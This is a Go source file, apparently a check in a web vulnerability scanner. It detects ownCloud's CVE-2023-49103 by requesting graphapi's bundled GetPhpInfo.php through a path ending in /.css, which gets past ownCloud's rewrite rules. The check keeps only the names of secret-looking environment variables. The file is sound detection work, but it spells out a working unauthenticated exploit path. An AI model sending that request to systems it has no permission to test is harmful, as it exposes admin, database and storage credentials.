package apps

import (
	"bytes"
	"context"
	"encoding/json"
	"net/http"
	"net/url"
	"regexp"
	"sort"
	"strings"

	"github.com/adcaudill/yawast2/internal/engine"
	"github.com/adcaudill/yawast2/internal/versions"
	"github.com/adcaudill/yawast2/pkg/finding"
)

func init() { engine.Register(OwnCloudGraphAPI{}) }

const ruleOwnCloudPhpinfo = "app.owncloud.cve-2023-49103"

// owncloudPhpinfo is graphapi's bundled test page, reached past ownCloud's
// rewrite rules by a path that looks like a stylesheet.
const owncloudPhpinfo = "/apps/graphapi/vendor/microsoft/microsoft-graph/tests/GetPhpInfo.php/.css"

// owncloudSecretName matches phpinfo()'s environment rows whose names
// suggest secrets: only names are kept.
var owncloudSecretName = regexp.MustCompile(`<td class="e">([A-Z][A-Z0-9_]*(?:PASS|SECRET|KEY|TOKEN)[A-Z0-9_]*) ?</td>`)

// OwnCloudGraphAPI checks ownCloud Server for CVE-2023-49103 (graphapi
// 0.2.0 to 0.3.0, bundled before 10.13.3): a test page in a library it
// ships calls phpinfo(), and a path ending in /.css slips past the rewrite
// rules, without credentials. In containers, phpinfo() shows the
// environment: the admin password, database and mail credentials, storage
// keys. Exploited widely (CISA KEV).
//
// It reads /status.php (ownCloud and its version; where that doesn't rule
// it out) and asks for that page: phpinfo() served is the finding. Only
// the names of environment variables that look like secrets are kept, not
// the page. One GET request. Validated on 10.12.1 and 10.13.4 in
// test/labs/owncloud.
type OwnCloudGraphAPI struct{}

func (OwnCloudGraphAPI) Meta() engine.Meta {
	return engine.Meta{
		ID:   "apps.owncloud-graphapi",
		Name: "ownCloud graphapi phpinfo() disclosure (CVE-2023-49103)",
		Description: "On ownCloud, asks for graphapi's GetPhpInfo.php through /.css: phpinfo() served means the " +
			"environment's secrets are readable without credentials. Only secret-looking variable names are kept.",
		Phase:         engine.PhaseActive,
		Intrusiveness: engine.Safe,
		Tags:          []string{"apps", "owncloud", "php", "disclosure"},
		Rules:         []string{ruleOwnCloudPhpinfo},
	}
}

func (OwnCloudGraphAPI) Run(ctx context.Context, env *engine.Env) error {
	st, err := env.HTTP.Get(ctx, env.Target.ResolveReference(&url.URL{Path: "/status.php"}).String())
	if err != nil || st.Response.StatusCode != http.StatusOK {
		return nil
	}
	var s struct {
		Version     string `json:"versionstring"`
		ProductName string `json:"productname"`
	}
	if json.Unmarshal(st.Body, &s) != nil || !strings.Contains(s.ProductName, "ownCloud") {
		return nil
	}
	if pv, ok := versions.ParseVersion(s.Version); ok {
		fixed, _ := versions.ParseVersion("10.13.3")
		if versions.Compare(pv, fixed) >= 0 {
			env.Note("ownCloud " + s.Version + " is 10.13.3 or later: CVE-2023-49103 not tried")
			return nil
		}
	}
	u := env.Target.ResolveReference(&url.URL{Path: owncloudPhpinfo}).String()
	ex, err := env.HTTP.Get(ctx, u)
	if err != nil || ex.Response.StatusCode != http.StatusOK || !bytes.Contains(ex.Body, []byte("phpinfo()")) {
		return nil
	}
	names := map[string]bool{}
	for _, m := range owncloudSecretName.FindAllSubmatch(ex.Body, -1) {
		if len(names) < 12 {
			names[string(m[1])] = true
		}
	}
	var list []string
	for n := range names {
		list = append(list, n)
	}
	sort.Strings(list)
	ev := ex.Evidence()
	if ev.Response != nil {
		ev.Response.Body = "" // phpinfo(): the environment's secrets, kept out of the report
	}
	ev.Highlight = "phpinfo()"
	ev.Data = map[string]string{"version": s.Version, "secret_like_variables": strings.Join(list, ", "),
		"shown": "graphapi's GetPhpInfo.php printed phpinfo(), the server's environment with it, without credentials " +
			"(the page isn't kept)"}
	env.Emit(finding.Finding{RuleID: ruleOwnCloudPhpinfo, Confidence: finding.ConfidenceCertain,
		Location: finding.Location{URL: u, Method: http.MethodGet}, Evidence: ev})
	return nil
}
